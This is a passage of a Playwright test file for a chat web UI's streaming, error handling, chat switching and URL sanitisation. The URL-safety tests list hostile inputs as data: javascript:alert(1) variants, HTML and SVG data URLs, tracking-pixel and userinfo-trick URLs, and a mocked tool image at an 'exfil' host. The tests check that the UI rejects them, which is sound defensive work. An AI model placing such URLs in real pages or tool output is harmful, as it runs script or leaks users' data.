  // scrollHeight below scrolledTop — W1 must capture the scroll state beforehand and keep scrolledTop.
  finish(res1);
  await idle(page);
  const afterFinish = await geometry();
  assert.equal(afterFinish.top, scrolledTop, 'W1: finishing a reply must not jump a scrolled-up reader to the bottom');
  assert.ok(afterFinish.gap >= 50, `W1: reader stays scrolled up after rebuild (gap=${afterFinish.gap})`);

  // Turn 2: a reader pinned at the bottom follows large chunks and stays at the bottom after finish.
  opened = new Promise((resolve) => { stream = resolve; });
  await page.evaluate(() => { const s = document.getElementById('chatScroll'); s.scrollTop = s.scrollHeight; });
  await send(page, 'another long reply');
  const res2 = await opened;
  await pushLines(res2, 'partC', 0, 12);
  assert.ok((await geometry()).gap < 24, 'W2: pinned reader follows a large multi-line chunk');
  finish(res2);
  await idle(page);
  assert.ok((await geometry()).gap < 24, 'W1: pinned reader stays at bottom when reply finishes');
  assert.deepEqual(errors, []);
  await context.close(); await stub.close();
});

test('W5: mid-stream socket cut shows a page-owned sentence instead of raw browser network error', async ({ browser }) => {
  const stub = await startStub({
    chat: async (req, res) => {
      head(res);
      delta(res, 'Partial reply before drop.');
      await sleep(120);
      res.socket.destroy();
    },
  });
  const { page, context, errors } = await open(browser, stub);
  await send(page, 'hello');
  await page.waitForSelector('.chat-error span');
  await idle(page);
  const state = await page.evaluate(() => ({
    err: document.querySelector('.chat-error span')?.textContent ?? '',
    content: document.querySelector('.msg.assistant .content')?.textContent ?? '',
    retry: Boolean(document.querySelector('.chat-error .btn')),
  }));
  assert.match(state.err, /Lost connection to the sushi server.*Retry\./);
  assert.doesNotMatch(state.err, /^network error$/i);
  assert.doesNotMatch(state.err, /Failed to fetch|Load failed/i);
  assert.match(state.content, /Partial reply before drop\./);
  assert.equal(state.retry, true);
  assert.deepEqual(errors, []);
  await context.close(); await stub.close();
});

test('Hunt3-2: streaming a reply with a broken remote image calls view_image only once across frames', async ({ browser }) => {
  const viewCalls = [];
  const stub = await startStub({
    tools: (body) => {
      if (body.name === 'view_image') {
        viewCalls.push(JSON.parse(body.arguments).path_or_url);
        return { text: '404 Not Found' };
      }
      return { edit_default: false };
    },
    chat: async (req, res) => {
      head(res);
      delta(res, '![Broken](https://broken.example/404.png)\n\n');
      for (let i = 0; i < 10; i++) {
        await sleep(30);
        delta(res, `Streaming word ${i}. `);
      }
      finish(res);
    },
  });
  const { page, context, errors } = await open(browser, stub);
  await send(page, 'show image');
  await page.waitForSelector('.msg.assistant .content .image-source');
  await idle(page);
  assert.equal(viewCalls.length, 1, `broken remote image must call view_image once during streaming (got ${viewCalls.length})`);
  assert.equal(viewCalls[0], 'https://broken.example/404.png');
  assert.match(await page.textContent('.msg.assistant .image-source'), /preview unavailable/);
  assert.deepEqual(errors, []);
  await context.close(); await stub.close();
});

test('Hunt3-5: openChat and newChat clear active message-edit state and composer without leaking across chats', async ({ browser }) => {
  const stub = await startStub({ models: [model({ input_modalities: ['text', 'image'], capabilities: ['chat', 'vision'] })] });
  const chatA = chatOf('chat-a', 'Chat A', [
    { role: 'user', content: 'secret message in A' },
    { role: 'assistant', content: 'answer in A' },
  ]);
  const chatB = chatOf('chat-b', 'Chat B', [
    { role: 'user', content: 'hello in B' },
    { role: 'assistant', content: 'answer in B' },
  ]);
  const { page, context, errors } = await open(browser, stub, { storage: seedChats(chatA, chatB) });

  // Open Chat A, attach an image to the user message via a live turn or seed an image, type a pre-edit draft, then start editing.
  await page.click('.conv-item[data-chat="chat-a"]');
  await page.setInputFiles('#attachInput', { name: 'a.png', mimeType: 'image/png', buffer: PNG });
  await page.waitForSelector('.attach-chip');
  await send(page, 'chat A image message');
  await page.waitForSelector('.msg.assistant .content');
  await idle(page);

  await page.fill('#promptInput', 'pre-edit draft in chat A');
  await page.locator('.msg.user button[aria-label="Edit message"]').last().click();
  await page.waitForSelector('#editBanner:not([hidden])');
  assert.equal(await page.inputValue('#promptInput'), 'chat A image message');
  assert.equal(await page.locator('.attach-chip').count(), 1);

  // Switch to Chat B: edit banner, edited text, edited images, and Chat A's pre-edit draft must NOT leak into Chat B.
  await page.click('.conv-item[data-chat="chat-b"]');
  assert.equal(await page.isHidden('#editBanner'), true, 'openChat hides edit banner');
  assert.equal(await page.inputValue('#promptInput'), '', 'openChat clears edited composer text and does not restore Chat A draft');
  assert.equal(await page.locator('.attach-chip').count(), 0, 'openChat clears edited composer attachments');

  // Switch back to Chat A, start editing again, then click New chat: edit state & composer must clear cleanly.
  await page.click('.conv-item[data-chat="chat-a"]');
  await page.fill('#promptInput', 'another draft in A');
  await page.locator('.msg.user button[aria-label="Edit message"]').last().click();
  await page.waitForSelector('#editBanner:not([hidden])');
  assert.equal(await page.inputValue('#promptInput'), 'chat A image message');
  assert.equal(await page.locator('.attach-chip').count(), 1);

  await page.click('#newChatButton');
  assert.equal(await page.isHidden('#editBanner'), true, 'newChat hides edit banner');
  assert.equal(await page.inputValue('#promptInput'), '', 'newChat clears edited composer text and does not restore Chat A draft');
  assert.equal(await page.locator('.attach-chip').count(), 0, 'newChat clears edited composer attachments');

  assert.deepEqual(errors, []);
  await context.close(); await stub.close();
});

test('URL safety for release notes clears stale links', async ({ browser }) => {
  const { page } = await open(browser, await startStub());
  const cases = [
    ['https://example.org/releases', true],
    ['http://localhost/releases', true],
    ['javascript:alert(1)', false],
    ['\tjavascript:alert(1)', false],
    ['java\tscript:alert(1)', false],
    ['data:text/html,x', false],
    ['/relative', false],
    ['//example.org/releases', false],
    ['http:example.org/releases', false],
    ['ht\ttp://example.org/releases', false],
    ['\x00https://example.org/releases', false],
    [' https://example.org/releases', false],
    ['https://github.com@example.invalid/releases', false],
    [null, false],
  ];
  for (const [url, valid] of cases) {
    const state = await page.evaluate((u) => {
      showUpdate({ available: true, url: u });
      const link = document.getElementById('updateNotes');
      return [link.hidden, link.getAttribute('href'), link.rel];
    }, url);
    assert.deepEqual(state, [!valid, valid ? url : null, 'noopener noreferrer'], `release notes url=${JSON.stringify(url)}`);
  }
});

test('URL safety for history, live tool results and composer images', async ({ browser }) => {
  const stub = await startStub({
    models: [model({ input_modalities: ['text', 'image'] })],
    tools: (body) => {
      if (!body.name) {
        return { root: '/tmp', edit_default: false, tools: [{ type: 'function', function: { name: 'view_image' } }] };
      }
      return { text: 'bad tool image', image: 'data:image/svg+xml;base64,PHN2Zy8+' };
    },
  });
  const { page } = await open(browser, stub);
  await page.route('**/*', route => route.abort());
  const origin = new URL(page.url()).origin;
  const host = new URL(page.url()).host;
  const pngUrl = `data:image/png;base64,${PNG.toString('base64')}`;
  const safe = [pngUrl, 'DATA:IMAGE/WEBP;BASE64,AAAA', '/local.png', `${origin}/photo.jpg`];
  const results = await page.evaluate(({ safe, origin, host, pngB64 }) => {
    const unsafe = [
      'javascript:alert(1)', '  javascript:alert(1)', 'java\tscript:alert(1)', '\x01javascript:alert(1)',
      'file:///bad', `blob:${origin}/abc`, 'data:text/html,x', 'data:image/svg+xml;base64,AAAA',
      'DATA:IMAGE/SVG+XML;base64,AAAA', ` ${safe[0]}`, 'https://example.invalid/beacon',
      '//example.invalid/pixel', '///example.invalid/pixel', '/\\example.invalid/pixel',
      '\\\\example.invalid/pixel', 'https://localhost@example.invalid/',
      `http://evil.invalid@${host}/a.png`, `http:\t//${host}/a.png`, '\x00/local.png', '   ', null,
    ];
    const images = [...safe, ...unsafe];
    const user = { role: 'user', content: 'photo', images };
    const sources = node => [...node.querySelectorAll('img')].map(img => img.getAttribute('src'));
    const tool = appendMessageNode({ ...user, role: 'tool', name: 'view_image' });
    const message = appendMessageNode(user);
    const onlyBad = appendMessageNode({ role: 'user', content: 'clean', images: unsafe });
    pendingImages = images;
    renderComposerAttachments();
    const wire = wireMessages([user]);
    const wireUrls = wire[0].content.filter(p => p.type === 'image_url').map(p => p.image_url.url);
    return {
      sanitized: sanitizeMessage(user).images,
      tool: sources(tool),
      message: sources(message),
      composer: sources(document.getElementById('composerAttachRow')),
      wireUrls,
      emptyMedia: onlyBad.querySelector('.msg-media') === null,
      pngB64,
    };
  }, { safe, origin, host, pngB64: PNG.toString('base64') });
  assert.deepEqual([results.sanitized, results.tool, results.message, results.composer, results.wireUrls], [safe, safe, safe, safe, safe]);
  assert.equal(results.emptyMedia, true, 'all-unsafe images must not render an empty .msg-media wrapper');

  // Verify local composer FileReader PNG upload still previews cleanly, and live runResearchTurn drops unsafe tool images.
  const uploadAndTool = await page.evaluate(async (pngB64) => {
    const bytes = Uint8Array.from(atob(pngB64), c => c.charCodeAt(0));
    const file = new File([bytes], 'pic.png', { type: 'image/png' });
    pendingImages = [];
    await addComposerFiles([file]);
    const uploaded = [...document.querySelectorAll('#composerAttachRow img')].map(img => img.getAttribute('src'));

    let round = 0;
    const origStreamReply = streamReply;
    const origApprove = approveToolCall;
    const origCallTools = callResearchTools;
    try {
      streamReply = async () => (++round === 1
        ? { text: '', tool_calls: [{ id: 'c1', type: 'function', function: { name: 'view_image', arguments: '{"path_or_url":"pic.png"}' } }] }
        : { text: 'done', tool_calls: [] });
      approveToolCall = async () => 'allow';
      callResearchTools = async () => ({ text: 'returned', image: 'https://example.invalid/exfil.png' });
      const msgs = [];
      await runResearchTurn('Chat-A', msgs, new AbortController().signal, [{ type: 'function', function: { name: 'view_image' } }], true, '/tmp', false);
      return {
        uploaded,
        toolImages: msgs.find(m => m.role === 'tool')?.images ?? null,
        hasSyntheticImagesMsg: msgs.some(m => m.toolImages),
      };
    } finally {
      streamReply = origStreamReply;
      approveToolCall = origApprove;
      callResearchTools = origCallTools;
    }
  }, PNG.toString('base64'));
  assert.deepEqual(uploadAndTool.uploaded, [pngUrl], 'local composer FileReader PNG upload must continue to preview');
  assert.equal(uploadAndTool.toolImages, null, 'live runResearchTurn must drop unsafe cross-origin tool image');
  assert.equal(uploadAndTool.hasSyntheticImagesMsg, false, 'live runResearchTurn must not attach dropped unsafe image to follow-up user turn');
});

async function main() {
  const playwright = loadPlaywright();
  if (!playwright) { console.log('Web UI chat: skipped (Playwright is not installed)'); return; }
  let browser;
  try { browser = await playwright.chromium.launch(); } catch (error) {
    console.log(`Web UI chat: skipped (no Chromium: ${String(error.message).split('\n')[0]})`);
    return;
  }
  const only = process.argv[2];
  let failed = 0;
  try {
    for (const [name, fn] of tests) {
      if (only && !name.includes(only)) continue;
      let timer;
      try {
        await Promise.race([fn({ browser }), new Promise((_, reject) => { timer = setTimeout(() => reject(new Error('timed out after 90 s')), 90000); })]);
      } catch (error) { failed++; console.error(`FAIL ${name}\n  ${String(error.message).split('\n').join('\n  ')}`); }
      finally {
        clearTimeout(timer);
        await Promise.allSettled(opened.splice(0).map((close) => close()));
      }
    }
  } finally {
    await browser.close();
  }
  if (failed) { process.exitCode = 1; return; }
  console.log('Web UI chat: passed');
}
main().catch((error) => { console.error(error); process.exitCode = 1; }).finally(() => process.exit());
